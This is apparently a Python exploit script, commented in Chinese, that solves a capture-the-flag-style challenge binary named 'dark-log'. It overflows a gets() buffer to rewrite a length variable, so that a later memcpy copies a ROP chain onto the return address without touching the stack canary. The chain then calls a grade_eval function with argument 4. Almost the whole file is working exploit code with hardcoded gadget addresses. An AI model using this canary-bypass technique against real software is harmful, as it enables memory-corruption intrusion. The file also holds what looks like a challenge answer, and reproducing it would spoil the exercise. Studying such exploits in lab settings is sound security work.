#!/usr/bin/env python3
"""payload_canary.py：dark-log 有 canary，硬闯会被 __stack_chk_fail 拦，这里不碰 canary。

input 里 gets 之后还有一次 memcpy：目标 = logMsg + f.len，
长度固定 128，而 f.len 这个局部变量在 gets 的覆盖范围内。
gets 只写 280 字节（canary 之前停），同时把 f.len 改成 0xa8，
让 memcpy 的目标正好落在返回地址 rbp+8，于是输入前 128 字节
被复制到返回地址区，canary 从头到尾没动过。
前 128 字节里直接放 ROP：pop rdi -> 4 -> grade_eval。
"""
import sys
import struct

p64 = lambda x: struct.pack("<Q", x)

POP_RDI_RET = 0x4018A3         # dark-log 里的 pop rdi ; ret
GRADE_EVAL = 0x401677

# gets 覆盖的前 128 字节：memcpy 会把它复制到 rbp+8
chain = p64(POP_RDI_RET) + p64(4) + p64(GRADE_EVAL)
chain += b"B" * (128 - len(chain))

# f.len 在缓冲区偏移 0x100 处，把它改成 0xa8（32 位 int）
# 目标基址是 rbp-0xa0（sub rdx,-0x80），加 0xa8 正好是 rbp+8
body = chain + b"B" * (0x100 - len(chain))
body += struct.pack("<i", 0xa8)

# 再补到 280 字节（0x118），正好停在 canary 前面，canary 保持原样
payload = body + b"B" * (0x118 - len(body))
assert len(payload) == 0x118

sys.stdout.buffer.write(payload)
